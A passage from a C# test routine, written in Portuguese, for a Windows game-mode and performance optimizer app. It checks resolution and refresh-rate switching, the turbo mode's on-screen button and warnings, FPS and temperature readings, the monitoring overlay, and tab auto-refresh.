        Verificar(resolucoes.Count > 0 && resolucoes.All(x => Sistema.MudarResolucao(x, true) == null) && Sistema.MudarResolucao("123 x 45", true) != null, "o Windows aceita todas as resoluções da lista");
        // Monitor de 100 Hz com o Windows em 60: trocar a resolução não pode subir os Hz.
        Func<int, int, int, int, byte[]> modoFalso = (l, a, hz, op) => { var m = new byte[220]; BitConverter.GetBytes(32).CopyTo(m, 168); BitConverter.GetBytes(l).CopyTo(m, 172); BitConverter.GetBytes(a).CopyTo(m, 176); BitConverter.GetBytes(op).CopyTo(m, 180); BitConverter.GetBytes(hz).CopyTo(m, 184); return m; };
        var modosFalsos = new[] { modoFalso(1280, 720, 100, 0), modoFalso(1280, 720, 60, 0), modoFalso(1280, 720, 59, 0), modoFalso(1600, 900, 100, 0), modoFalso(1600, 900, 60, 0), modoFalso(1920, 1080, 60, 2), modoFalso(1920, 1080, 75, 0) };
        Func<string, int, int> hzDe = (t, hz) => BitConverter.ToInt32(Sistema.ComHz(modosFalsos, t, hz), 184);
        Verificar(hzDe("1280 x 720", 60) == 60 && hzDe("1280 x 720", 59) == 59 && hzDe("1600 x 900", 59) == 60 && hzDe("1280 x 720", 100) == 100 && hzDe("1920 x 1080", 60) == 75 && Sistema.ComHz(modosFalsos, "800 x 600", 60) == null, "trocar a resolução mantém os Hz do Windows");
        Sistema.SalvarLinhas("jogos.txt", new[] { real + "|1280 x 720, 100 Hz|cheia" });
        Verificar(Sistema.TelaDoJogo(real) == "1280 x 720|cheia" && !resolucoes.Any(x => x.Contains("Hz")), "escolha antiga com Hz continua valendo, sem os Hz");
        using (var falso1 = new Form { StartPosition = FormStartPosition.Manual, Bounds = new Rectangle(100, 100, 800, 600) })
        {
            falso1.Show();
            var cheiaArea = Screen.PrimaryScreen.Bounds;
            bool antesCheia = Sistema.Encheu(falso1.Handle, cheiaArea);
            Sistema.Encher(falso1.Handle, cheiaArea);
            Application.DoEvents();
            bool depoisCheia = Sistema.Encheu(falso1.Handle, cheiaArea);
            Sistema.DevolverJanelas();
            Application.DoEvents();
            Verificar(!antesCheia && depoisCheia && falso1.Bounds == new Rectangle(100, 100, 800, 600), "janela vai para a tela cheia e volta ao tamanho de antes");
        }
        var abas = j.Controls.OfType<TabControl>().Single();
        var paginas = abas.TabPages.Cast<TabPage>().ToList();
        Func<TabPage, bool> livre = p => ((Pagina)p.Tag).Lista.Enabled;
        int redesenhos = 0;
        j.Invalidated += (s, e) => redesenhos++;
        Func<bool> piscou = () => { Application.DoEvents(); redesenhos = 0; for (int i = 0; i < 3; i++) { j.MostrarModoJogo(); Application.DoEvents(); } return redesenhos > 0; };
        var controles = abas.TabPages[1].Controls.OfType<FlowLayoutPanel>().Single(x => x.Dock == DockStyle.Top);
        var modos = controles.Controls.OfType<FlowLayoutPanel>().SelectMany(x => x.Controls.OfType<RadioButton>()).ToList();
        var caixa = modos.Single(x => x.Text == "Modo jogo");
        var soTurbo = modos.Single(x => x.Text == "Modo turbo");
        Action<string> foto = f => { using (var b = new Bitmap(j.Width, j.Height)) { j.Update(); using (var g = Graphics.FromImage(b)) { var h = g.GetHdc(); PrintWindow(j.Handle, h, 2); g.ReleaseHdc(h); } b.Save(Path.Combine(args[0], f)); } };
        // Sair do jogo desliga o turbo. Sem serviço nem plano salvo, nada muda no Windows; a área de trabalho já está aberta.
        if (Sistema.AreaDeTrabalhoAberta)
        {
            Func<string> sair = () => { var t = j.SairDoJogo(); while (!t.IsCompleted) { Application.DoEvents(); Thread.Sleep(20); } return t.Result; };
            Action ligar = () => { Sistema.SalvarLinhas("modojogo.txt", new[] { "teste" }); Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado" }); };
            ligar();
            string fim1 = sair();
            Verificar(!Sistema.ModoJogo && !Sistema.TurboLigado && fim1.Contains("Modo Turbo encerrado"), "sair do jogo desliga o turbo");
            ligar();
            using (File.Open(Path.Combine(Sistema.Pasta, "turbo.txt"), FileMode.Open, FileAccess.Read, FileShare.Read)) fim1 = sair();
            Verificar(!Sistema.ModoJogo && Sistema.TurboLigado && fim1.StartsWith("Área de trabalho de volta") && fim1.Contains("CONTINUA LIGADO"), "falha ao desligar o turbo é avisada");
            fim1 = sair();
            Verificar(Sistema.TurboLigado && !fim1.ToLower().Contains("turbo"), "sem modo jogo, o turbo comum fica como está");
            File.Delete(Path.Combine(Sistema.Pasta, "turbo.txt"));
        }
        // Do mouse para a borda mais perto, sem passar da tela.
        var telaTeste = new Rectangle(-1000, 0, 1000, 600);
        Func<int, int, string> borda = (x, y) => { var b = BotaoDesligar.NaBorda(new Point(x, y), telaTeste, 40); return b.X.ToString("0.##", System.Globalization.CultureInfo.InvariantCulture) + " " + b.Y.ToString("0.##", System.Globalization.CultureInfo.InvariantCulture); };
        Verificar(borda(-990, 300) == "0 0.5" && borda(-5, 300) == "1 0.5" && borda(-500, 10) == "0.5 0" && borda(-500, 590) == "0.5 1" && borda(500, 900) == "1 1" && borda(-3000, -50) == "0 0", "botão na tela gruda na borda mais perto");
        var area0 = Screen.PrimaryScreen.WorkingArea;
        // Janela reaberta no modo jogo, sem parar o Windows Explorer e sem processar o relógio que abre o vigia.
        if (!Sistema.ModoJogo)
        {
            Sistema.SalvarLinhas("modojogo.txt", new[] { "teste" });
            try
            {
                var inteira = j.Size;
                j.MostrarModoJogo();
                j.Show();
                var tela = j.Controls.OfType<TableLayoutPanel>().Single();
                var botao = tela.Controls.OfType<Button>().Single();
                Verificar(tela.Visible && !abas.Visible && j.Width * 2 < inteira.Width && j.Height * 2 < inteira.Height && tela.ClientRectangle.Contains(botao.Bounds) && Math.Abs(botao.Left + botao.Width / 2 - tela.Width / 2) <= 2 && tela.Controls.OfType<Label>().Any(x => x.Text == "teste") && tela.Controls.OfType<Label>().Any(x => x.Text.StartsWith("● Abrindo")) && tela.Controls.OfType<Label>().Any(x => x.Text.Contains("Aguarde")), "modo jogo encolhe a janela e mostra o jogo e o botão");
                // Botão na borda da tela: aparece por cima sem tirar o foco, muda de lugar, clica e pode ser desativado.
                var borda1 = j.Flutuante;
                var aoClicar = borda1.AoClicar;
                int cliques = 0;
                borda1.AoClicar = () => cliques++;
                Action<int> clicar = m => { SendMessageW(borda1.Handle, m, (IntPtr)(m == 0x201 ? 1 : 0), (IntPtr)(borda1.Height / 2 << 16 | borda1.Width / 2)); Application.DoEvents(); };
                borda1.Mostrar(true);
                clicar(0x201);
                clicar(0x202);
                Verificar(borda1.Visible && (GetWindowLongW(borda1.Handle, -20) & 8) != 0 && cliques == 1 && GetForegroundWindow() != borda1.Handle, "botão na tela fica por cima, clica e não tira o foco");
                var canto = Screen.PrimaryScreen.WorkingArea;
                borda1.Arrastar(new Point(canto.Left + 30, canto.Top + canto.Height / 2));
                borda1.Salvar();
                using (var outro = new BotaoDesligar())
                {
                    outro.Mostrar(true);
                    Verificar(borda1.Left == canto.Left && outro.Location == borda1.Location && outro.Ligado, "botão na tela lembra o lugar");
                    outro.Mostrar(false);
                }
                var comBotao = controles.Controls.OfType<CheckBox>().Single(x => x.Text == "Botão de encerrar na tela");
                comBotao.Checked = false;
                bool sumiu = !borda1.Visible;
                using (var outro = new BotaoDesligar()) sumiu &= !outro.Ligado;
                comBotao.Checked = true;
                Verificar(sumiu && borda1.Visible, "desativar o botão na tela vale na hora e fica salvo");
                borda1.AoClicar = aoClicar;
                Verificar(paginas.All(livre), "nenhuma aba é lida durante o jogo");
                Verificar(!piscou(), "modo jogo não pisca");
                foto("tela-jogo.png");
            }
            finally { Sistema.EncerrarModoJogo(); }
            j.MostrarModoJogo();
            Verificar(abas.Visible && caixa.Enabled && j.Width > area0.Width / 2, "janela normal volta depois do modo jogo");
            j.Flutuante.Mostrar(false);
        }
        else j.Show();
        Verificar(!livre(paginas[0]) && paginas.Skip(1).All(livre), "só a aba visível é lida ao abrir");
        Verificar(!piscou(), "janela normal não pisca");
        foreach (var p in paginas)
        {
            // A tela aparece ainda antes de a leitura responder; leituras rápidas terminam dentro do DoEvents.
            var pag = (Pagina)p.Tag;
            bool cobriu = pag.Espera.Visible;
            pag.Espera.VisibleChanged += (s, e) => cobriu |= pag.Espera.Visible && pag.TextoEspera.Text.StartsWith("Carregando");
            abas.SelectedTab = p;
            Application.DoEvents();
            Verificar(cobriu, "tela de carregando na aba " + p.Text);
            if (pag.Espera.Visible) { Thread.Sleep(60); Application.DoEvents(); }
            if (pag.Espera.Visible) foto("carregando" + paginas.IndexOf(p) + ".png");
        }
        // Mudar a largura da janela não pode cortar o quadro do turbo nem deixar uma barra horizontal à toa.
        abas.SelectedIndex = 1;
        int larguraAntes = j.Width, cortes = 0;
        foreach (bool jogando in new[] { false, true })
        {
            (jogando ? caixa : soTurbo).Checked = true;
            for (int i = 0; i < 25; i++)
            {
                j.Width = larguraAntes - i * larguraAntes / 151;
                Application.DoEvents();
                if (controles.Height != controles.GetPreferredSize(new Size(controles.Width, 0)).Height || ((ListaSuave)((Pagina)paginas[1].Tag).Lista).BarraSobrando) cortes++;
            }
        }
        j.Width = larguraAntes;
        soTurbo.Checked = true;
        Verificar(cortes == 0, "quadro do turbo inteiro em qualquer largura da janela");
        {
            // Só com o turbo marcado: no modo jogo, o relógio da janela abriria o vigia.
            var flutua = j.Flutuante;
            Action<int> mouse = n => SendMessageW(flutua.Handle, n, (IntPtr)(n == 0x201 ? 1 : 0), (IntPtr)(flutua.Height / 2 << 16 | flutua.Width / 2));
            Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado" });
            flutua.Mostrar(true);
            // Escondido na borda; com o mouse em cima, aparece inteiro e depois se esconde de novo.
            int fino = flutua.Width, alto = flutua.Height;
            mouse(0x200);
            bool abriu = flutua.Width == alto && flutua.Left == area0.Left;
            for (int i = 0; i < 40 && flutua.Width != fino; i++) { Application.DoEvents(); Thread.Sleep(25); }
            Verificar(fino * 2 < alto && abriu && flutua.Width == fino, "botão na tela se esconde na borda e aparece com o mouse");
            // Clique sem querer: pergunta antes, e "Não" deixa tudo como está.
            string pergunta = null;
            using (var espia = new System.Windows.Forms.Timer { Interval = 100, Enabled = true })
            {
                espia.Tick += (s, e) =>
                {
                    IntPtr aviso = IntPtr.Zero;
                    int dono = 0;
                    do { aviso = FindWindowExW(IntPtr.Zero, aviso, "#32770", j.Text); if (aviso != IntPtr.Zero) GetWindowThreadProcessId(aviso, out dono); } while (aviso != IntPtr.Zero && dono != Process.GetCurrentProcess().Id);
                    var t = new System.Text.StringBuilder(500);
                    if (aviso == IntPtr.Zero || GetWindowTextW(GetDlgItem(aviso, 0xFFFF), t, t.Capacity) == 0) return;
                    pergunta = t.ToString();
                    PostMessageW(aviso, 0x111, (IntPtr)7, IntPtr.Zero);
                };
                mouse(0x201);
                mouse(0x202);
            }
            Verificar(pergunta != null && pergunta.StartsWith("Encerrar o modo turbo?") && Sistema.TurboLigado, "encerrar pergunta antes, e Não mantém o modo ligado");
            File.Delete(Path.Combine(Sistema.Pasta, "turbo.txt"));
            Sistema.RestaurarPrioridades();
            flutua.Mostrar(false);
        }
        abas.SelectedIndex = 0;
        var fim = DateTime.Now.AddSeconds(40);
        while (DateTime.Now < fim && paginas.Any(p => !livre(p))) { Application.DoEvents(); Thread.Sleep(50); }
        using (var este = Process.GetCurrentProcess()) Verificar(string.Equals(Sistema.Caminho(este), este.MainModule.FileName, StringComparison.OrdinalIgnoreCase), "caminho do programa");
        Verificar(Process.GetProcessesByName("avp").Concat(Process.GetProcessesByName("avpui")).Concat(Process.GetProcessesByName("MsMpEng")).All(p => Sistema.Caminho(p) == null), "antivírus fica fora da lista de fechar");
        var muitas = Enumerable.Range(1, 33).Select(i => "item " + i).ToList();
        Verificar(Janela.Resumir(muitas).Split('\n').Length < 16 && Janela.Resumir(muitas).Contains("mais 21") && Janela.Resumir(muitas.Take(12).ToList()).EndsWith("item 12"), "confirmação com muitos itens cabe na tela");
        var area = Screen.PrimaryScreen.WorkingArea;
        Verificar(j.Width <= area.Width && j.Height <= area.Height, "janela cabe na tela");
        // Jogo que não abre: arquivo e atalho quebrados de verdade; o turbo é só o arquivo que diz "ligado", nada é parado nem fechado.
        string semJogo = Path.Combine(Sistema.Pasta, "jogo quebrado.exe"), semAlvo = Path.Combine(Sistema.Pasta, "atalho quebrado.lnk");
        File.WriteAllText(semJogo, "isto não é um programa");
        dynamic atalho = ((dynamic)Activator.CreateInstance(Type.GetTypeFromProgID("WScript.Shell"))).CreateShortcut(semAlvo);
        atalho.TargetPath = @"C:\nao existe\jogo.exe";
        atalho.Save();
        bool achouBotao = false;
        Func<string, bool, string> falhar = (arquivo, ligado) =>
        {
            string lido = null;
            int voltas = 0;
            using (var espia = new System.Windows.Forms.Timer { Interval = 200, Enabled = true })
            {
                espia.Tick += (s, e) =>
                {
                    // Só os avisos deste processo: o Otimizador aberto pelo usuário tem o mesmo título.
                    IntPtr aviso = IntPtr.Zero;
                    int dono = 0;
                    do { aviso = FindWindowExW(IntPtr.Zero, aviso, "#32770", j.Text); if (aviso != IntPtr.Zero) GetWindowThreadProcessId(aviso, out dono); } while (aviso != IntPtr.Zero && dono != Process.GetCurrentProcess().Id);
                    if (aviso == IntPtr.Zero || ++voltas < 4) return; // espera o Windows desenhar, senão a foto sai preta
                    var t = new System.Text.StringBuilder(2000);
                    GetWindowTextW(GetDlgItem(aviso, 0xFFFF), t, t.Capacity);
                    if (t.Length == 0) return; // o Windows ainda não escreveu o texto: tenta na próxima volta
                    lido = t.ToString();
                    Rectangle r;
                    GetWindowRect(aviso, out r); // Width e Height trazem a direita e a base
                    using (var b = new Bitmap(r.Width - r.X, r.Height - r.Y))
                    {
                        using (var g = Graphics.FromImage(b)) { var h = g.GetHdc(); PrintWindow(aviso, h, 2); g.ReleaseHdc(h); }
                        b.Save(Path.Combine(args[0], "aviso-" + Path.GetExtension(arquivo).Substring(1) + (ligado ? "" : "-sem-turbo") + ".png"));
                    }
                    // O caminho que o aviso ensina precisa existir.
                    if (ligado) { soTurbo.Checked = true; achouBotao = controles.Controls.OfType<Button>().Any(x => x.Text.StartsWith("Encerrar Modo Turbo") && x.Enabled); foto("aviso-janela.png"); caixa.Checked = true; }
                    PostMessageW(aviso, 0x10, IntPtr.Zero, IntPtr.Zero); // WM_CLOSE
                };
                if (ligado) Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado" });
                var t2 = j.prepararTurbo(() => j.TentarJogo(() => { Sistema.AbrirArquivo(arquivo); return ""; }));
                var limite = DateTime.Now.AddSeconds(20);
                while (!t2.IsCompleted && DateTime.Now < limite) { Application.DoEvents(); Thread.Sleep(20); }
                File.Delete(Path.Combine(Sistema.Pasta, "turbo.txt"));
            }
            Console.WriteLine("       " + (lido ?? "(nenhum aviso)").Replace("\n", "\n       "));
            return lido ?? "";
        };
        foreach (string quebrado in new[] { semJogo, semAlvo })
        {
            string lido = falhar(quebrado, true);
            Verificar(lido.StartsWith("O modo jogo não ligou: ") && lido.Contains("O Modo Turbo continua ligado") && lido.Contains("atalho do jogo está quebrado") == (quebrado == semAlvo) && !Sistema.ModoJogo && Sistema.AreaDeTrabalhoAberta, "aviso quando o jogo não abre (" + Path.GetExtension(quebrado) + ")");
        }
        // Jogo já aberto: vai direto para a confirmação, que diz que ele continua; responder "Não" não muda nada.
        string aberto = "otimizador-aberto-" + Process.GetCurrentProcess().Id, exeAberto = Path.Combine(Path.GetTempPath(), aberto + ".exe");
        File.Copy(Application.ExecutablePath, exeAberto, true);
        var jaAberto = Process.Start(new ProcessStartInfo(exeAberto, "--jogo-falso") { UseShellExecute = false });
        try
        {
            for (int i = 0; i < 100 && jaAberto.MainWindowHandle == IntPtr.Zero; i++) { Thread.Sleep(100); jaAberto.Refresh(); }
            Sistema.SalvarLinhas("modojogo.txt", new[] { @"C:\nao existe\jogo.exe" });
            Sistema.RestaurarPrioridades(); // com o turbo marcado, o relógio da janela pode ter priorizado um programa em tela cheia
            bool cedo = Sistema.JogoApareceu();
            Sistema.SalvarLinhas("modojogo.txt", new[] { exeAberto });
            bool achou = Sistema.JogoApareceu();
            Verificar(!cedo && achou, "aviso de abrindo sai quando a janela do jogo aparece");
            File.Delete(Path.Combine(Sistema.Pasta, "modojogo.txt"));
            var avisos = new List<string>();
            int esperas = 0;
            using (var espia = new System.Windows.Forms.Timer { Interval = 200, Enabled = true })
            {
                espia.Tick += (s, e) =>
                {
                    IntPtr aviso = IntPtr.Zero;
                    int dono = 0;
                    do { aviso = FindWindowExW(IntPtr.Zero, aviso, "#32770", j.Text); if (aviso != IntPtr.Zero) GetWindowThreadProcessId(aviso, out dono); } while (aviso != IntPtr.Zero && dono != Process.GetCurrentProcess().Id);
                    if (aviso == IntPtr.Zero || ++esperas < 4) return;
                    var t = new System.Text.StringBuilder(2000);
                    GetWindowTextW(GetDlgItem(aviso, 0xFFFF), t, t.Capacity);
                    avisos.Add(t.ToString());
                    Rectangle r;
                    GetWindowRect(aviso, out r);
                    using (var b = new Bitmap(r.Width - r.X, r.Height - r.Y))
                    {
                        using (var g = Graphics.FromImage(b)) { var h = g.GetHdc(); PrintWindow(aviso, h, 2); g.ReleaseHdc(h); }
                        b.Save(Path.Combine(args[0], "aviso-aberto.png"));
                    }
                    PostMessageW(aviso, 0x111, (IntPtr)7, IntPtr.Zero);
                };
                var t3 = j.Jogar(exeAberto);
                var limite = DateTime.Now.AddSeconds(20);
                while (!t3.IsCompleted && DateTime.Now < limite) { Application.DoEvents(); Thread.Sleep(20); }
                Verificar(t3.IsCompleted && t3.Result == null && avisos.Count == 1 && avisos[0].StartsWith("SALVE TUDO ANTES") && avisos[0].Contains("(já está aberto e continua)") && avisos[0].Contains("Continuam abertos: " + aberto) && !Sistema.ModoJogo && !Sistema.TurboLigado && !jaAberto.HasExited, "com o jogo aberto, só pede a confirmação, e ele continua");
            }
        }
        finally { jaAberto.Kill(); jaAberto.WaitForExit(); for (int i = 0; i < 20 && File.Exists(exeAberto); i++) try { File.Delete(exeAberto); } catch (UnauthorizedAccessException) { Thread.Sleep(100); } }
        soTurbo.Checked = true;
        Verificar(achouBotao, "botão que o aviso manda clicar existe");
        string semTurbo = falhar(semJogo, false);
        Verificar(semTurbo != "" && !semTurbo.ToLower().Contains("turbo"), "sem turbo ligado, o aviso não fala dele");
        Action bombear = () => { for (int i = 0; i < 10; i++) { Application.DoEvents(); Thread.Sleep(20); } };
        // Monitoramento: um jogo falso a 100 FPS com um quadro lento a cada cem; nada pede administrador.
        const int falso = 999999;
        long agora = Stopwatch.GetTimestamp(), ms = Stopwatch.Frequency / 1000, t0 = agora - 20000 * ms;
        Sistema.MedirPrograma(falso);
        for (int i = 0; t0 < agora - 100 * ms; i++) { t0 += (i % 100 == 99 ? 50 : 10) * ms; Sistema.AnotarQuadro(falso, t0, false); Sistema.AnotarQuadro(falso, t0 + ms, true); Sistema.AnotarQuadro(1234, t0, false); }
        var quadros = Sistema.TemposDeQuadro(falso);
        var conta = new Dictionary<string, float>();
        Sistema.CalcularFps(quadros, conta);
        Verificar(conta["fps"] > 93 && conta["fps"] < 101 && Math.Abs(conta["low"] - 20) < 1, "FPS e 1% low (" + conta["fps"].ToString("N1") + " e " + conta["low"].ToString("N1") + ")");
        Sistema.MedirPrograma(1234);
        Sistema.AnotarQuadro(1234, Stopwatch.GetTimestamp(), true);
        Verificar(Sistema.TemposDeQuadro(falso).Count == 0 && Sistema.TemposDeQuadro(1234).Count == 0, "trocar de jogo zera a contagem");
        conta.Clear();
        Sistema.CalcularFps(new List<float>(), conta);
        Verificar(conta.Count == 0, "sem quadros, sem FPS");
        // Temperatura: limite de 100 °C e 58 de folga; leitura inválida; Ryzen comum, com desconto fixo e sem resposta.
        Verificar(Sistema.TemperaturaIntel(100L << 16, 0x80000000L | 58L << 16) == 42 && float.IsNaN(Sistema.TemperaturaIntel(100L << 16, 58L << 16)) && float.IsNaN(Sistema.TemperaturaIntel(null, 1)), "temperatura Intel");
        Verificar(Sistema.TemperaturaRyzen(500L << 21, "Ryzen 5 5600X") == 62.5f && Sistema.TemperaturaRyzen(800L << 21 | 0x80000, "Ryzen 7 2700X") == 41 && Sistema.TemperaturaRyzen(500L << 21, "Ryzen 7 1700X") == 42.5f && float.IsNaN(Sistema.TemperaturaRyzen(null, "")), "temperatura AMD");
        Verificar(string.Join("|", Sistema.SepararLinha("\"C:\\Program Files\\PawnIO\\x.exe\" -uninstall")) == @"C:\Program Files\PawnIO\x.exe|-uninstall" && string.Join("|", Sistema.SepararLinha(@"C:\Program Files\a.exe /x /s")) == @"C:\Program Files\a.exe|/x /s" && Sistema.SepararLinha(null)[0] == "", "separar o comando de desinstalar");
        bool recusou = false;
        try { Sistema.Conferir(new MemoryStream(new byte[] { 1 }), new string('0', 64)); } catch (Exception) { recusou = true; }
        Sistema.Conferir(new MemoryStream(new byte[0]), "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855");
        Verificar(recusou, "arquivo baixado diferente é recusado");
        if (!Sistema.DriverInstalado) Verificar(Sistema.ServirTemperatura(Process.GetCurrentProcess().Id, "nao-existe", "") == 3, "sem driver, o leitor só avisa");
        // Gráfico: 1 ms de variação quase não mexe a linha; uma travada continua visível.
        Func<float, int> altura = pico =>
        {
            using (var b = new Bitmap(200, 100))
            {
                using (var g = Graphics.FromImage(b)) { g.Clear(Color.Black); Grafico.Desenhar(g, new Rectangle(0, 0, 200, 100), Enumerable.Range(0, 100).Select(i => i == 50 ? pico : 10f).ToList(), Color.White, 50); }
                return 80 - Enumerable.Range(0, 100).First(y => Enumerable.Range(0, 200).Any(x => b.GetPixel(x, y).R > 128));
            }
        };
        Verificar(altura(11) <= 4 && altura(45) > 50, "gráfico esconde variação pequena e mostra travada (" + altura(11) + " e " + altura(45) + ")");
        var nomes = new[] { "12th Gen Intel(R) Core(TM) i5-12400F", "Intel(R) Core(TM) i7-9700K CPU @ 3.60GHz", "Intel(R) Core(TM) Ultra 7 265K", "AMD Ryzen 5 5600X 6-Core Processor", "AMD Radeon RX 580 2048SP", "NVIDIA GeForce RTX 4060 Ti", "AMD Radeon(TM) Graphics" };
        Console.WriteLine("       " + string.Join("; ", nomes.Select(Sistema.NomeCurto)));
        Verificar(string.Join("|", nomes.Take(6).Select(Sistema.NomeCurto)) == "i5-12400F|i7-9700K|Ultra 7 265K|Ryzen 5 5600X|RX 580 2048SP|RTX 4060 Ti" && Sistema.NomeCurto(nomes[6]) != "", "nomes curtos da CPU e da placa");
        Verificar(new Sensor { Curto = "GPU", Peca = () => null }.Rotulo == "GPU" && new Sensor { Curto = "GPU", Peca = () => Sistema.NomeCurto("Microsoft Basic Display Adapter") }.Rotulo == "GPU" && new Sensor { Curto = "CPU", Peca = () => "i5-12400F" }.Rotulo == "i5-12400F", "peça não reconhecida aparece como CPU ou GPU");
        var sensor = new Sensor();
        foreach (float v in new[] { float.NaN, 5, 9, 2, float.NaN }) sensor.Anotar(v);
        for (int i = 0; i < 200; i++) sensor.Anotar(4);
        Verificar(sensor.Minimo == 2 && sensor.Maximo == 9 && sensor.Historico.Count == 205, "mínimo, máximo e histórico");
        Sistema.LerSensores();
        Thread.Sleep(300);
        var lidos = Sistema.LerSensores();
        Console.WriteLine("       " + string.Join("; ", lidos.Select(x => x.Key + "=" + x.Value.ToString("N1"))));
        Verificar(lidos["cpu"] >= 0 && lidos["cpu"] <= 100 && lidos["ram"] > 0, "sensores do processador e da memória");

        var pagMonitor = paginas.Single(p => p.Text == "Monitoramento");
        Verificar(paginas.IndexOf(pagMonitor) == paginas.Count - 2, "Monitoramento fica antes da Restauração");
        var monitor = j.Monitor;
        Console.WriteLine("       este PC não informa: " + string.Join(", ", Sistema.Faltam()));
        Verificar(!Sistema.Faltam().Any(lidos.ContainsKey) && new[] { "gputemp", "gpuclock", "gpuwatt" }.All(id => lidos.ContainsKey(id) != Sistema.Faltam().Contains(id)), "só fica de fora o que não tem leitura");
        var listaMonitor = ((Pagina)pagMonitor.Tag).Lista;
        abas.SelectedTab = pagMonitor;
        Verificar(listaMonitor.CheckedItems.Count == 7, "itens marcados de início");
        int ligouFps = 0;
        monitor.LigarFps = () => ligouFps++;
        listaMonitor.Items.Cast<ListViewItem>().Single(l => l.Text == "Memória de vídeo em uso").Checked = true;
        listaMonitor.Items[0].Checked = false;
        Verificar(string.Join(" ", Sistema.LerLinhas("monitor.txt").Skip(1)) == "low grafico gpu gputemp vram cpu ram", "escolha do que aparece é salva");
        Sistema.PararFps();
        listaMonitor.Items[0].Checked = true;
        bombear();
        Verificar(monitor.Painel.Linhas.Last().Id == "grafico" && monitor.Sensores.Any(x => x.Id == "cputemp"), "gráfico embaixo no jogo e temperatura da CPU na lista");
        int pedidos = 0;
        monitor.LigarTemperatura = () => pedidos++;
        Verificar(monitor.Sensores.All(x => listaMonitor.Items.Cast<ListViewItem>().Any(l => l.Text == x.Nome) != Sistema.Faltam().Contains(x.Id)), "a lista não mostra o que o PC não informa");
        Verificar(ligouFps == 1, "marcar FPS liga o medidor desligado");
        var itemTemp = listaMonitor.Items.Cast<ListViewItem>().Single(l => l.Text == "Processador: temperatura");
        itemTemp.Checked = true;
        bombear();
        int aoMarcar = pedidos;
        ((Pagina)pagMonitor.Tag).AoLer(); // como ao reabrir o programa com ela marcada
        bombear();
        int aoAbrir = pedidos;
        itemTemp.Checked = false;
        ((Pagina)pagMonitor.Tag).AoLer();
        bombear();
        Verificar(aoMarcar == 1 && aoAbrir == 2 && pedidos == 2 && !Sistema.LerLinhas("monitor.txt").Contains("cputemp"), "temperatura da CPU liga ao marcar e ao abrir a tela já marcada");
        var frente = GetForegroundWindow();
        monitor.Alternar();
        for (int i = 0; i < 60; i++) { var f = new Dictionary<string, float>(lidos); foreach (var x in conta) f[x.Key] = x.Value; Sistema.CalcularFps(quadros, f); f["gpu"] = 60 + i % 13 * 3; f["cpu"] = 40 + i % 7 * 4; monitor.Receber(f, quadros); }
        listaMonitor.Items[4].Selected = true;
        bombear();
        var painel = monitor.Painel;
        Console.WriteLine("       painel: visível " + painel.Visible + ", " + painel.Linhas.Count + " linhas, foco igual " + (GetForegroundWindow() == frente) + ", em " + painel.Bounds + ", nomes " + string.Join("; ", painel.Linhas.Where(x => x.Peca != null).Select(x => x.Rotulo)));
        Verificar(painel.Visible && painel.Linhas.Count == 8 && GetForegroundWindow() == frente && Screen.FromHandle(frente).Bounds.Contains(painel.Bounds), "painel aparece na tela sem tirar o foco");
        Verificar((GetWindowLongW(painel.Handle, -20) & 0x080800A8) == 0x080800A8, "painel deixa os cliques passarem e fica por cima");
        foto("monitor.png");
        painel.Quadros = quadros;
        using (var b = new Bitmap(painel.Width, painel.Height)) { painel.DrawToBitmap(b, new Rectangle(Point.Empty, painel.Size)); b.Save(Path.Combine(args[0], "painel.png")); }
        for (int i = 0; i < 15 && !Sistema.FpsAtivo; i++) bombear();
        Console.WriteLine("       medidor de FPS sem administrador: " + (Sistema.FpsAtivo ? "sim" : "não, esta conta precisa de administrador"));
        int desenhos = 0;
        painel.Paint += (s, e) => desenhos++;
        for (var fluido = Stopwatch.StartNew(); fluido.ElapsedMilliseconds < 1000; Thread.Sleep(5)) Application.DoEvents();
        Verificar(desenhos >= 12, "painel fluido (" + desenhos + " desenhos em 1 s)");
        PostMessageW(painel.Handle, 0x312, (IntPtr)1, IntPtr.Zero); // a tecla de atalho
        bombear();
        Verificar(!painel.Visible, "atalho esconde o painel");
        PostMessageW(painel.Handle, 0x312, (IntPtr)1, IntPtr.Zero);
        bombear();
        Verificar(painel.Visible, "atalho mostra o painel");
        monitor.Alternar();
        // Atualização automática: mantém marcas e linhas, salva a escolha e para no modo turbo.
        abas.SelectedIndex = 2;
        bombear();
        var abertosPag = (Pagina)abas.SelectedTab.Tag;
        Action<Pagina> renovar = q => { while (q.Renovando) bombear(); var t = q.Renovar(); while (!t.IsCompleted) bombear(); };
        var linha = abertosPag.Lista.Items[0];
        linha.Checked = true;
        renovar(abertosPag);
        Verificar(abertosPag.Lista.Items.Contains(linha) && linha.Checked && Sistema.LerLinhas("fechar.txt").SequenceEqual(new[] { linha.Text }), "atualizar sozinho mantém a marca, e a escolha fica salva");
        var relida = abertosPag.Rodar(null);
        while (!relida.IsCompleted) bombear();
        Verificar(abertosPag.Marcados.Count == 1 && abertosPag.Marcados[0].Nome == linha.Text, "escolha salva volta marcada");
        abertosPag.Lista.CheckedItems[0].Checked = false;
        Verificar(Sistema.LerLinhas("fechar.txt").Length == 0, "desmarcar apaga da escolha salva");
        abas.SelectedTab = paginas.Single(p => p.Text == "Ajustes do Windows"); // valores que não mudam sozinhos
        bombear();
        var inicio = (Pagina)abas.SelectedTab.Tag;
        Func<bool> atualizou = () => { while (inicio.Renovando) bombear(); var antiga = inicio.LidaEm = DateTime.Now.AddMinutes(-1); for (var w = Stopwatch.StartNew(); w.ElapsedMilliseconds < 2600 && inicio.LidaEm == antiga;) bombear(); return inicio.LidaEm != antiga; };
        bool viva = atualizou();
        Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado" });
        bool noTurbo = atualizou();
        File.Delete(Path.Combine(Sistema.Pasta, "turbo.txt"));
        Verificar(viva && !noTurbo && atualizou(), "tela se atualiza sozinha, para no turbo e volta depois");
        renovar(inicio);
        var pintura = new Pintura(inicio.Lista);
        renovar(inicio);
        bombear();
        pintura.ReleaseHandle();
        abas.SelectedIndex = 0;
        var visao = (Pagina)abas.SelectedTab.Tag;
        while (!visao.Lista.Enabled || visao.Renovando) bombear();
        bombear();
        var pinturaVisao = new Pintura(visao.Lista);
        string segundo = visao.Lista.Items.Cast<ListViewItem>().Single(l => l.Text == "Ligado há").SubItems[1].Text;
        for (var w = Stopwatch.StartNew(); w.ElapsedMilliseconds < 2200;) bombear();
        pinturaVisao.ReleaseHandle();
